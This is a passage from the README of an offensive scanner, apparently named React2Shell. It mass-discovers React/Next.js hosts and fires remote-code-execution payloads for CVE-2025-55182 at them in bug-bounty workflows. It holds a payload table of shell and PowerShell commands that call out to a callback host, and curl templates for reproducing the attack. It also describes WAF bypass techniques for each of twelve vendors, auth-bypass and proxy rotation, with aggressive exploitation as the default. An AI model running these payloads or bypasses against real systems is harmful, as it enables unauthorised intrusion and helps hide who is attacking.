3. ✅ **Uses**: Cached React endpoints from `{program}_react.txt`
4. ✅ **Runs**: React2Shell scanner (Step 3)
5. ✅ **Runs**: CVE correlation (Step 4)
6. ✅ **Runs**: Report generation (Step 5)

**Time savings:** Typically saves 60-90% of scan time (subfinder + httpx can take hours for large programs)

**Usage:**
```bash
# Auto-detect cached file from scan folder (recommended)
./fast_scan.sh program-name --use-react -o program-name-scan

# Explicit file path
./fast_scan.sh program-name --use-react program-name-scan/program-name_react.txt -o program-name-scan
```

**When to use:**
- Re-testing with different RCE payload options (e.g., adding callback URL, trying WAF bypass)
- Re-scanning after updating scanner code or payloads
- Testing safe mode vs aggressive mode on same targets
- Quick verification after target updates (React version changes, patches)

**Output files:** Results are timestamped to preserve history:
- `{program}_re-scan_results_20251208_143022.json`
- `{program}_re-scan_cve_enriched_20251208_143022.json`
- `{program}_re-scan_reports_20251208_143022/`

**Option 2: `--use-subs` (Skip subfinder only)**

This option skips only subdomain enumeration but re-runs tech detection. Useful when you want to refresh the React endpoint list.

**What it does:**
1. ✅ **Skips**: Subfinder subdomain enumeration (Step 1)
2. ✅ **Uses**: Cached subdomains from `{program}_subs.txt`
3. ✅ **Runs**: httpx tech detection (Step 2) - **re-detects React/Next.js sites**
4. ✅ **Runs**: React2Shell scanner (Step 3)
5. ✅ **Runs**: CVE correlation (Step 4)
6. ✅ **Runs**: Report generation (Step 5)

**Time savings:** Saves subfinder time (typically 30-50% of total scan time)

**Usage:**
```bash
# Auto-detect cached file from scan folder
./fast_scan.sh program-name --use-subs -o program-name-scan

# Explicit file path
./fast_scan.sh program-name --use-subs program-name-scan/program-name_subs.txt -o program-name-scan
```

**When to use:**
- Targets may have updated their React/Next.js versions since last scan
- You want to refresh the React endpoint list (new deployments, new subdomains)
- Subfinder results are still valid but tech detection needs updating
- Testing different httpx tech detection options

**Output files:** Results are timestamped to preserve history (same as `--use-react`)

**Comparison:**

| Option | Subfinder | httpx Tech Detection | React Scanner | Use Case |
|--------|-----------|---------------------|---------------|----------|
| Full scan | ✅ Runs | ✅ Runs | ✅ Runs | Initial discovery |
| `--use-subs` | ⏭ Skipped | ✅ Runs | ✅ Runs | Refresh React endpoints |
| `--use-react` | ⏭ Skipped | ⏭ Skipped | ✅ Runs | Fastest re-scan |

**Example workflow:**

```bash
# Day 1: Initial full scan
./fast_scan.sh google_domains.txt google-ai
# Creates: google-ai-scan/ with all cached files

# Day 2: Re-scan with callback URL (fast - uses cached React endpoints)
export CALLBACK_URL="https://webhook.site/YOUR-ID"
./fast_scan.sh google-ai --use-react -o google-ai-scan
# Creates: google-ai-scan/google-ai_re-scan_results_TIMESTAMP.json

# Day 3: Re-scan in safe mode (no RCE payloads)
./fast_scan.sh google-ai --use-react -o google-ai-scan --safe-mode
# Creates: google-ai-scan/google-ai_re-scan_results_TIMESTAMP.json

# Day 4: Refresh React endpoints (targets may have updated)
./fast_scan.sh google-ai --use-subs -o google-ai-scan
# Re-runs httpx, creates new React endpoints list
```

**Important notes:**
- Cached files are auto-detected from the `-o` output folder if you don't specify a file path
- Re-scan results are timestamped to preserve history (original results are never overwritten)
- You can still use all other options (callback URL, safe mode, threads, etc.) with re-scanning
- Re-scanning still requires the `PROXY` environment variable (scanner still needs proxy for RCE testing)

**Single target testing:**
```bash
# Create single-target file
echo "https://target.com" > single.txt

# Run aggressive scan on specific targets
# Note: PROXY and CALLBACK_URL env vars are used automatically if set
python -m src.scan -f single.txt -o result.json
```

### Checking Results

```bash
# View all RCE confirmed targets
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true)'

# Get key details
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true) | {url, payload: .rce_test.payload_used, endpoint: .rce_test.successful_endpoint}'
```

**Important Notes:**
- If `CALLBACK_URL` is set as an environment variable (from Initial Setup), aggressive mode will **automatically use it** for RCE verification. No need to specify `--callback` unless you want to override it.
- If `PROXY` is set as an environment variable, it will be used **automatically with highest priority** (even over `--proxy` command-line arguments). This allows you to set a default proxy globally.
- Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.

---

## Understanding Scan Modes

### Aggressive Mode (Default)

Sends RCE payloads to confirm vulnerability:

```bash
./fast_scan.sh domains.txt program-name
```

**Automatic Callback Usage:** If `CALLBACK_URL` is set as an environment variable (configured in Initial Setup), aggressive mode will **automatically use it** for RCE verification. You don't need to specify `--callback` unless you want to override the environment variable.

**What it does:**
1. OS fingerprints target (Windows/Linux)
2. Sends appropriate payloads (Unix shell / PowerShell)
3. Checks for RCE confirmation (X-Action-Redirect header, response body, callback if configured)
4. If RCE confirmed → stops scanning, reports immediately
5. If not confirmed → continues with indicator-based detection

**Output on RCE confirmation:**
```
================================================================================
[!!! RCE CONFIRMED !!!] https://target.com
================================================================================

  TARGET DETAILS:
  ---------------
  URL: https://target.com
  Payload: unix_shell
  Endpoint: /_next/rsc
  OS Detected: linux
  Verification Method: x-action-redirect

  REQUEST DETAILS:
  ----------------
  Method: POST
  Full URL: https://target.com/_next/rsc
  Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

  Headers Sent:
    Content-Type: multipart/form-data; boundary=...
    Next-Action: x
    Accept: */*

  CURL COMMAND (for reproduction):
  ---------------------------------
  curl -X POST 'https://target.com/_next/rsc' \
    -H 'Content-Type: multipart/form-data; boundary=...' \
    -H 'Next-Action: x' \
    --data-raw '...'

================================================================================
[SCANNING STOPPED] - Target confirmed vulnerable
================================================================================

[!] Full reproduction steps saved to results JSON
[!] See 'reproduction_steps' field for bug bounty report
```

### Safe Mode (Indicator-Only)

No code execution, just detects indicators:

```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**What it checks:**
- React/Next.js version detection
- RSC endpoint discovery
- Flight protocol markers
- Server Actions detection
- WAF protection
- Package.json exposure

---

## Advanced Features

### Payload Variants

The scanner tries multiple payload variants based on OS:

| Payload | OS | Command |
|---------|-----|---------|
| `unix_shell` | Linux | `sh -c "result=$((41*271)); curl -s <callback>?r=$result"` |
| `windows_powershell` | Windows | `powershell -c "$r=41*271; Invoke-WebRequest -Uri '<callback>?r=$r'"` |
| `lachlan_simple` | Both | Flight protocol exploitation via Function constructor |
| `webpack_gadget` | Both | Webpack-specific gadget chain |

**Verification:** All payloads calculate `41 * 271 = 11111`. This result appears in:
- `X-Action-Redirect` header
- Response body
- Callback URL parameter (`?r=11111`)

### Proxy IP Tracking (v2.25.0)

When a vulnerability is detected, the scanner automatically captures the proxy IP (exit node) that was used to initiate the payload request. This information is included in:

- **JSON Results**: `request_details.proxy_ip` field contains the exit node IP address
- **Console Output**: Displayed in the RCE confirmation banner under "REQUEST DETAILS"
- **Tracking**: Useful for correlating detections with specific proxy IPs for analysis

**Note:** The proxy IP is captured for your tracking purposes only. It is **not** included in the reproduction steps (which are designed for bug bounty programs to reproduce on their own infrastructure without proxy requirements).

**Example:**
```json
{
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "proxy_ip": "203.0.113.42"
  }
}
```

### WAF Bypass

The scanner includes intelligent WAF bypass capabilities with both generic and **vendor-specific** techniques.

**Automatic WAF Detection:**
When scanning, the scanner automatically detects the WAF vendor via response headers and applies appropriate bypass techniques:

```
[WAF] Detected: Cloudflare
[WAF] Blocked (403), trying junk data bypass
[WAF] Trying Cloudflare-specific bypasses
[WAF] Bypass successful: cloudflare_unicode
```

**Supported WAF Vendors with Specific Bypasses:**

| WAF Vendor | Detection | Bypass Techniques |
|------------|-----------|-------------------|
| **Cloudflare** | cf-ray, cf-cache-status headers | Unicode encoding, trusted proxy headers, chunked transfer, case mixing |
| **AWS WAF** | x-amz-cf-id, CloudFront headers | Double URL encoding, JSON syntax exploitation, charset confusion |
| **Akamai** | x-akamai-transformed header | Browser spoofing, cookie manipulation, realistic headers |
| **Imperva/Incapsula** | x-iinfo, visitor-id headers | Mixed encoding (hex+URL), Unicode, header injection |
| **ModSecurity** | mod_security in Server header | SQL comment tricks, null byte injection, tab substitution |
| **F5 BIG-IP** | bigip, f5 in Server header | HTTP parameter pollution, path normalization, encoding |
| **FortiWeb** | fortiweb, fortinet in headers | Mixed encoding, header manipulation |
| **Barracuda** | barracuda in Server header | Case randomization, null byte prefix |
| **Sucuri** | x-sucuri-id header | Unicode, double encoding, header spoofing |
| **Google Cloud Armor** | x-cloud-trace-context header | Unicode encoding, internal IP spoofing |
| **Fastly** | x-fastly-request-id header | Unicode, header manipulation |
| **Citrix NetScaler** | ns-cache header | Unicode encoding, header spoofing |

**Bypass Flow:**
1. **Initial payload** → If blocked (403/406/429):
2. **Generic junk data bypass** (128KB random data prepended) → If still blocked:
3. **Vendor-specific bypasses** (up to 5 techniques based on detected WAF)

**Bypass Techniques Include:**
- **Encoding bypasses**: Unicode (%uXXXX), double URL encoding, mixed hex/URL
- **Header manipulation**: X-Forwarded-For, X-Real-IP, X-Originating-IP spoofing
- **Content-Type variations**: Changing content types to bypass inspection
- **Case manipulation**: Random case to evade pattern matching
- **Comment injection**: SQL-style comments (/**/) to break patterns
- **Browser spoofing**: Realistic User-Agent and browser headers

**Research Sources:**
- [Awesome-WAF](https://github.com/0xInfection/Awesome-WAF) - WAF detection and bypass techniques
- [Team82/Claroty Research](https://www.picussecurity.com/resource/blog/waf-bypass-using-json-based-sql-injection-attacks) - JSON-based WAF bypasses
- [Hacken WAF Bypass Cheat Sheet](https://hacken.io/discover/how-to-bypass-waf-hackenproof-cheat-sheet/)

### Callback Verification

For definitive RCE proof, use a callback URL. See [Step 4: Configure API Credentials](#step-4-configure-api-credentials) for setup instructions.

### CVE Correlation (Automatic)

The scanner automatically correlates scan findings with known CVEs from the NVD (National Vulnerability Database). This feature is **enabled by default** and runs after vulnerabilities are detected.

**How it works:**
1. After detecting vulnerabilities, the scanner analyzes detected technologies (React version, Next.js version, RSC endpoints)
2. Queries NVD API (if `NVD_API_KEY` is set) or uses local CVE database
3. Searches for related CVEs based on:
   - Detected React version (e.g., "React 19.0.0")
   - Detected Next.js version (e.g., "Next.js 14.1.0")
   - React Server Components indicators
   - General React/Next.js security advisories
4. Returns CVE details including:
   - CVE ID and description
   - CVSS severity scores
   - Published dates
   - Reference links

**Output:**
- Console output shows related CVEs found with severity ratings
- Enriched report file (`*_enriched.json`) contains full CVE details
- CVE summary with affected target counts

**Example output:**
```
CVE CORRELATION
============================================================
[+] Using NVD API key for enhanced lookups

Related CVEs Found: 3
  [CRITICAL] CVE-2025-55182 - 5 target(s)
       React Server Components RCE via malicious RSC payload...
  [HIGH] CVE-2024-34350 - 3 target(s)
       Next.js Server Actions redirect bypass...
```

**Note:** CVE correlation can be disabled with `--no-correlate` flag, but it's recommended to keep it enabled for comprehensive vulnerability assessment.

---

## Results & Reporting

### Output Files

All files in `{program}-scan/` folder:

| File | Description |
|------|-------------|
| `{program}_subs.txt` | Discovered subdomains |
| `{program}_httpx.json` | Tech detection results |
| `{program}_react.txt` | Filtered React/Next.js URLs |
| `{program}_results.json` | **Main results with RCE confirmation** |
| `{program}_cve_enriched.json` | **CVE-enriched results with NVD search data** (includes related CVEs, CVSS scores, references) |
| `{program}_reports/` | Bug bounty reports |

### Results JSON Structure

```json
{
  "url": "https://target.com",
  "rce_confirmed": true,
  "confidence": "critical",
  "confidence_score": 100,
  "rce_test": {
    "rce_confirmed": true,
    "payload_used": "unix_shell",
    "successful_endpoint": "/_next/rsc",
    "os_detected": {"os": "linux", "confidence": "high"}
  },
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "body": "...",
    "response_status": 200,
    "response_headers": {...},
    "proxy_ip": "203.0.113.42"
  },
  "curl_command": "curl -X POST ...",
  "reproduction_steps": "... (full analyst guide) ..."
}
```

### Bug Bounty Reporting

#### AI-Enhanced Reports (Recommended)

If you have an Anthropic API key configured, generate professional AI-enhanced reports:

```bash
# Generate AI-enhanced reports
python -m src.reporting.cli -i results.json -o reports/ --ai

# Or with explicit API key
python -m src.reporting.cli -i results.json -o reports/ --ai --api-key "sk-ant-..."
```

**AI-enhanced reports include:**
- **Executive Summary** - Non-technical overview for stakeholders
- **Impact Analysis** - Business risk assessment with CVSS scoring
- **Detailed Reproduction Steps** - Step-by-step manual verification process
- **Technical Evidence** - Request/response details, curl commands
- **Remediation Guidance** - Context-aware fix recommendations
- **Professional Formatting** - Bug bounty platform-ready format

**Static reports (default, no API key needed):**
```bash
python -m src.reporting.cli -i results.json -o reports/
```

#### For RCE Confirmed Findings

The `reproduction_steps` field in results JSON contains a complete analyst guide:

1. **Vulnerability explanation** - CVE-2025-55182, affected versions
2. **Manual verification process** - Step-by-step instructions for program to reproduce
3. **Callback setup** - webhook.site instructions
4. **Request details** - headers, payload, expected result
5. **Curl command** - ready to copy/paste
6. **Verification checklist** - What to look for to confirm exploitation
7. **Impact statement** - CVSS 10.0, attack scenarios
8. **Remediation** - upgrade instructions

**Note:** The `proxy_ip` field in `request_details` captures the exit node IP that was used to initiate the payload. This is included for your tracking purposes but is not part of the reproduction steps (which are for the bug bounty program to reproduce on their own infrastructure).

#### Evidence to Collect

1. Screenshot of RCE confirmation output
2. Screenshot of webhook.site showing callback
3. The curl command from results
4. Response headers (especially `X-Action-Redirect`)

---

## Troubleshooting

**🔧 Common issues and step-by-step solutions.**

---

### ❌ Error: "PROXY not set" or "PROXY environment variable required"

**Problem:** The scanner can't find your proxy configuration.

**Solution:**

**Step 1: Check if PROXY is set**
```bash
echo $PROXY
```

**If empty or nothing shows:**

**Step 2: Set PROXY environment variable**
```bash
# Replace YOUR_USERNAME and YOUR_PASSWORD with your actual Webshare.io credentials
export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"

# Verify it's set
echo $PROXY
```

**Step 3: Make it persistent (so it survives reboots)**
```bash
# Add to ~/.bashrc
echo 'export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"' >> ~/.bashrc

# Reload configuration
source ~/.bashrc

# Verify again
echo $PROXY
```

**⚠️ Important:**
- ❌ **Don't use `sudo`** when setting environment variables - it doesn't preserve them
- ✅ Make sure you're using your actual Webshare.io username and password
- ✅ The format must be exactly: `http://username:password@p.webshare.io:80`

**Still not working?**
- Make sure you're in the same terminal session where you set the variable
- Try opening a new SSH session and check again
- Verify your Webshare.io credentials are correct

---

### ❌ Error: SSL/Certificate errors

**Problem:** Certificate verification fails for internal domains or custom CAs.

**Solution:**

**Option 1: Use custom CA certificate**
```bash
# For internal domains with custom CA
./scripts/fast_scan.sh domains.txt program-name --ca-cert /path/to/ca.pem
```

**Option 2: Disable SSL verification (not recommended for production)**
```bash
# Use the scanner directly with SSL verification disabled
python -m src.scan -f domains.txt --no-verify-ssl
```

**⚠️ Warning:** Disabling SSL verification reduces security. Only use for testing.

---

### ⏱️ Problem: Scan running very slow

**Problem:** Scan is taking too long or seems stuck.

**Solution:**

**Step 1: Reduce thread count**
```bash
# Reduce threads (default is 50, try 20)
./scripts/fast_scan.sh domains.txt program-name -t 20
```

**Step 2: Skip CVE correlation (if not needed)**
```bash
# Skip CVE correlation to speed up scan
./scripts/fast_scan.sh domains.txt program-name --no-correlate
```

**Step 3: Check if scan is actually running**
```bash
# Reattach to screen session to check progress
screen -r scan-session

# Or check if process is running
ps aux | grep fast_scan
```

**💡 Tips:**
- Large scans (100+ domains) can take hours - this is normal
- Subdomain discovery is usually the slowest part
- Use `--use-react` for re-scans to skip discovery (much faster)

---

### ❌ Problem: RCE not confirming but indicators found

**Problem:** Scanner finds indicators but can't confirm RCE.

**Possible causes and solutions:**

**Cause 1: Target may have patched version**
- **Solution:** Check if target updated React/Next.js since scan
- **Action:** Re-scan to verify current version

**Cause 2: WAF may be blocking**
- **Solution:** Scanner should try WAF bypasses automatically
- **Action:** Check scan output for WAF detection messages
- **Manual test:** Try with different WAF bypass techniques

**Cause 3: Callback URL not set correctly**
- **Solution:** Verify callback URL is set and accessible
```bash
# Check if callback URL is set
echo $CALLBACK_URL

# Should show: https://webhook.site/YOUR-ID

# Test callback URL manually
curl "https://webhook.site/YOUR-ID?test=123"
# Check webhook.site browser tab - you should see the request
```

**Cause 4: Proxy issues**
- **Solution:** Verify proxy is working
```bash
# Test proxy connection
curl -x $PROXY https://httpbin.org/ip
# Should return a different IP (your proxy IP)
```

---

### ❌ Error: "command not found: subfinder" or "command not found: httpx"

**Problem:** Go tools are not in your PATH.

**Solution:**

**Step 1: Check if tools are installed**
```bash
# Check if tools exist in ~/go/bin
ls ~/go/bin/subfinder
ls ~/go/bin/httpx
```

**Step 2: Add Go bin to PATH**
```bash
# Add to PATH
echo 'export PATH=$PATH:~/go/bin' >> ~/.bashrc

# Reload configuration
source ~/.bashrc

# Verify
subfinder -version
httpx -version
```

**Step 3: If tools don't exist, reinstall**
```bash
# Reinstall subfinder
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest

# Reinstall httpx
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
```

---

### ❌ Error: "No module named 'requests'" or Python import errors

**Problem:** Python dependencies not installed or virtual environment not activated.

**Solution:**

**Step 1: Make sure you're in the React2Shell directory**
```bash
cd ~/React2Shell
```

**Step 2: Activate virtual environment**
```bash
source venv/bin/activate

# Verify: you should see (venv) in your prompt
```

**Step 3: Reinstall dependencies**
```bash
# Upgrade pip
pip install --upgrade pip

# Install dependencies
pip install -r requirements.txt

# Verify installation
pip list | grep requests
```

---

### ❌ Error: "Permission denied" when running scripts

**Problem:** Scripts are not executable.

**Solution:**

**Step 1: Make scripts executable**
```bash
cd ~/React2Shell
chmod +x scripts/*.sh
```

**Step 2: Verify permissions**
```bash
ls -la scripts/
# Should show 'x' (executable) permissions
```

---

### ❌ Problem: Screen session not working

**Problem:** Can't detach/reattach to screen sessions.

**Solution:**

**Detach from screen:**
1. Hold **Ctrl**
2. Press **A** (while holding Ctrl)
3. Release both keys
4. Press **D**

**⚠️ Important:** 
- Don't press Ctrl+D (that closes the terminal)
- Use Ctrl+A, then D (two separate key presses)

**Reattach to screen:**
```bash
# List all screen sessions
screen -ls

# Reattach to session
screen -r scan-session

# If session is attached elsewhere, force reattach
screen -dr scan-session
```

---

### 💡 Still having issues?

**Check these:**
1. ✅ All [Prerequisites](#prerequisites) are met
2. ✅ [Installation & Setup](#installation--setup) completed successfully
3. ✅ Environment variables are set (`echo $PROXY`, `echo $CALLBACK_URL`)
4. ✅ Virtual environment is activated (see `(venv)` in prompt)
5. ✅ You're in the React2Shell directory (`pwd` should show `/root/React2Shell`)

**Get more help:**
- Review the [Command Reference](#command-reference) section
- Check scan output for specific error messages
- Verify all tools are installed: `python3 --version`, `go version`, `subfinder -version`

---

## Command Reference

### fast_scan.sh

```
Usage: ./fast_scan.sh DOMAINS_FILE OUTPUT_PREFIX [OPTIONS]
       ./fast_scan.sh OUTPUT_PREFIX --use-react FILE -o SCAN_FOLDER [OPTIONS]

Options:
  -p, --proxy URL       Proxy URL (PROXY env var has priority if both are set)
  -t, --threads N       Number of threads (default: 50)
  -o, --output DIR      Output directory
  -d, --depth N         Subdomain depth (1-5)
  -l, --log             Enable logging
  --ca-cert FILE        Custom CA certificate
  --no-correlate        Disable CVE correlation

Aggressive Mode Options (all enabled by default):
  --callback URL        Webhook for RCE verification (or set CALLBACK_URL env var)
  --safe-mode           Disable ALL active testing (indicator-only scan)
  --no-payload-test     Disable RCE payload testing only
  --no-waf-bypass       Disable WAF bypass attempts only
  --no-correlate        Disable CVE correlation (enabled by default)

Cache Options:
  --use-react [FILE]    Skip discovery, use cached React endpoints
  --use-subs [FILE]     Skip subfinder, use cached subdomains
```

### Advanced: Direct Modular CLI Usage

**When to use the CLI vs `./fast_scan.sh`:**

| Use Case | Tool | Why |
|----------|------|-----|
| **Full attack surface scan** (subdomain discovery → tech detection → scanning) | `./fast_scan.sh` | Handles the complete pipeline |
| **Re-scan with cached files** | `./fast_scan.sh --use-react` | Use cached React endpoints from previous scan |
| **You already have target URLs** (no discovery needed) | `python -m src.scan` | Skip subfinder/httpx, scan directly |
| **Quick single target test** | `python -m src.scan -u URL` | Fast, no setup needed |
| **Integration into other tools** | `python -m src.scan` | Easy to call from scripts/CI/CD |
| **Programmatic usage** | Import `ReactScanner` class | Use as a Python library |
| **Custom workflows** | `python -m src.scan` | Full control over options |

**Key difference:**
- `./fast_scan.sh` = **Full pipeline** (subfinder → httpx → scanner → CVE correlation → reports)
- `./fast_scan.sh --use-react` = **Re-scan** (uses cached React endpoints, skips discovery)
- `python -m src.scan` = **Just the scanner** (scans targets you provide, no discovery, no CVE correlation, no reports)

**When to use `python -m src.scan` (direct scanner):**
- ✅ You already have a list of React/Next.js URLs to scan (from another tool)
- ✅ You want to scan specific targets without running discovery
- ✅ Quick single target testing
- ✅ Integration into your own scripts/tools/CI/CD
- ✅ Programmatic usage in Python

**When to use `./fast_scan.sh --use-react` (re-scan with cached files):**
- ✅ Re-scanning targets from a previous full scan
- ✅ Using cached React endpoints from `{program}_react.txt`
- ✅ Want the full pipeline (CVE correlation + reports) but skip discovery
- ✅ Testing different scan modes on same targets

**Important:** `--use-react` and `--use-subs` are options for `./fast_scan.sh`, NOT for `python -m src.scan`. The direct scanner doesn't have discovery features - it only scans targets you provide.

**Example use cases for direct scanner:**
```bash
# You already have targets from another tool
# Note: If PROXY env var is set, it will be used automatically (no need for --proxy)
cat my_targets.txt | python -m src.scan -f /dev/stdin

# Quick single target test
# Note: PROXY and CALLBACK_URL env vars are used automatically if set
python -m src.scan -u https://target.com

# Integration into your own script
python -m src.scan -f targets.txt -o results.json && python my_custom_processor.py results.json
```

The scanner has been refactored into a modular architecture. You can use the direct scanner:

```bash
# Basic usage - scan targets you already have
python -m src.scan -f TARGETS [OPTIONS]

# Single target (PROXY and CALLBACK_URL env vars used automatically if set)
python -m src.scan -u https://target.com

# File-based scan with all options
# Note: PROXY and CALLBACK_URL env vars have priority over --proxy/--callback flags
python -m src.scan -f targets.txt \
    -o results.json \
    -v \
    -t 10 \
    --timeout 20

# Safe mode (indicator-only, no RCE)
python -m src.scan -f targets.txt --safe-mode

# Generate reports (separate command)
python -m src.reporting.cli -i results.json -o reports/ --confidence medium

# Generate AI-enhanced reports (requires ANTHROPIC_API_KEY)
python -m src.reporting.cli -i results.json -o reports/ --ai
```

**Full Command Reference:**
```
Required:
  -f, --file FILE       Target URLs file (or use -u for single URL)

Options:
  --proxy URL           Proxy URL (PROXY env var has priority if both are set)
  -o, --output FILE      Output JSON file
  -v, --verbose         Verbose output
  -t, --threads N       Threads (default: 5)
  --timeout N           Timeout seconds (default: 20)
  --delay FLOAT         Base delay between requests (default: 1.0)
  --no-random-delay     Disable random delay variation

Security:
  --verify-ssl          Enable SSL certificate verification
  --ca-cert PATH        Path to custom CA certificate bundle
  --skip-internal       Skip internal domains (default: enabled)

Aggressive Mode (default ON):
  --callback URL        Webhook for RCE verification (or CALLBACK_URL env)
  --safe-mode           Disable all active testing
  --no-payload-test     Disable RCE payloads only
  --no-waf-bypass       Disable WAF bypass only
  --no-cve-correlation  Disable CVE correlation

CVE Correlation:
  --nvd-api-key KEY     NVD API key (or NVD_API_KEY env var)

Other:
  --researcher HANDLE   Bug bounty handle for X-Bug-Bounty-Handle header
  --log-file PATH       Log all output to file
```

### Report Generation CLI

Generate bug bounty reports from scan results:

```bash
python -m src.reporting.cli -i results.json -o reports/ [OPTIONS]
```

**Options:**
```
Required:
  -i, --input FILE      Input JSON file from scanner

Options:
  -o, --output-dir DIR  Output directory for reports (default: reports/)
  --confidence LEVEL    Minimum confidence level: high, medium, low, all (default: high)

AI-Enhanced Reports:
  --ai                  Enable AI-enhanced report generation
  --api-key KEY         Anthropic API key (or set ANTHROPIC_API_KEY env var)

Environment Variables:
  ANTHROPIC_API_KEY     Anthropic API key for AI-enhanced reports
```

**Examples:**
```bash
# Static reports (no API key needed)
python -m src.reporting.cli -i results.json -o reports/

# AI-enhanced reports
export ANTHROPIC_API_KEY="sk-ant-api03-..."
python -m src.reporting.cli -i results.json -o reports/ --ai

# AI reports with explicit key
python -m src.reporting.cli -i results.json -o reports/ --ai --api-key "sk-ant-..."

# Only high confidence findings
python -m src.reporting.cli -i results.json -o reports/ --confidence high --ai
```

**Note:** The shell scripts (`./fast_scan.sh` and `./scan_program.sh`) internally use the new modular CLI (`python -m src.scan`). All functionality has been migrated to the modular architecture.

---

## Important Notes

- **Automatic Environment Variable Usage**:
  - If `PROXY` is set as an environment variable, it will be used **automatically with highest priority** (even over `--proxy` command-line arguments). This allows you to set a default proxy globally.
  - If `CALLBACK_URL` is set as an environment variable, aggressive mode will automatically use it for RCE verification. No need to specify `--callback` unless you want to override it.
  - If `NVD_API_KEY` is set as an environment variable, it will be used automatically for enhanced CVE lookups.
  - If `ANTHROPIC_API_KEY` is set as an environment variable, it will be available for AI-enhanced report generation (use `--ai` flag with reporting CLI).
- **Screen Sessions**: Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.
- **Ethical Use**: The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Assetnote Scanner](https://github.com/assetnote/react2shell-scanner)
- [lachlan2k POCs](https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc)

---

## Project Structure

The codebase has been refactored into a modular structure for better maintainability:

```
React2Shell/
├── src/                          # Source code
│   ├── __init__.py
│   ├── scan.py                   # Main scanner CLI entry point
│   ├── utils/                    # Shared utilities (6 modules)
│   │   ├── config.py            # Configuration management
│   │   ├── logger.py             # Tee-style logging
│   │   ├── validators.py         # Input validation
│   │   ├── network.py            # Network utilities
│   │   ├── cache.py              # Response caching
│   │   └── trackers.py           # Dead host tracking
│   ├── scanner/                  # Core scanning logic (10 modules)
│   │   ├── constants.py          # Scanner constants
│   │   ├── payloads.py           # RCE payload generation
│   │   ├── os_fingerprint.py     # OS detection
│   │   ├── proxy_manager.py     # Proxy rotation
│   │   ├── waf_detector.py       # WAF detection
│   │   ├── waf_bypasses.py       # Vendor-specific WAF bypasses
│   │   ├── auth_bypass.py        # Auth bypass attempts
│   │   ├── client.py             # HTTP client
│   │   ├── detector.py           # Vulnerability detection
│   │   └── scanner.py            # Main ReactScanner class
│   ├── cve/                      # CVE correlation (3 modules)
│   │   ├── database.py           # Local CVE database
│   │   ├── nvd_client.py         # NVD API client
│   │   └── correlator.py         # CVE correlator
│   ├── reporting/                # Report generation (4 modules)
│   │   ├── generator.py          # Report generation
│   │   ├── ai_enhancer.py        # AI-enhanced reports (Claude API)
│   │   ├── analyzer.py           # Result analysis
│   │   └── cli.py                # Report CLI
│   └── discovery/                # Placeholder for future work
├── tests/                        # Test suite
│   ├── unit/                     # Unit tests
│   ├── integration/              # Integration tests
│   └── fixtures/                 # Test fixtures and mock data
├── scripts/                       # Shell scripts
│   ├── fast_scan.sh              # Fast scan wrapper
│   └── scan_program.sh           # Full scan program
├── docs/                         # Documentation
├── .env.example                  # Environment variables template
├── requirements.txt              # Python dependencies
├── requirements-dev.txt          # Development dependencies
├── pyproject.toml                # Python package configuration
├── pytest.ini                    # Pytest configuration
├── LICENSE                       # MIT License
└── README.md                     # This file
```

**Key Benefits:**
- ✅ **Modular Design**: Each component has a single responsibility
- ✅ **Easy Testing**: Modules can be tested independently (organized in `tests/` directory)
- ✅ **Better Maintainability**: Changes are isolated to specific modules
- ✅ **Type Safety**: Full type hints throughout
- ✅ **Documentation**: Comprehensive docstrings and structure docs
- ✅ **Package Ready**: `pyproject.toml` for modern Python packaging
- ✅ **Test Configuration**: `pytest.ini` for standardized testing

## License

See LICENSE file for details.

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.
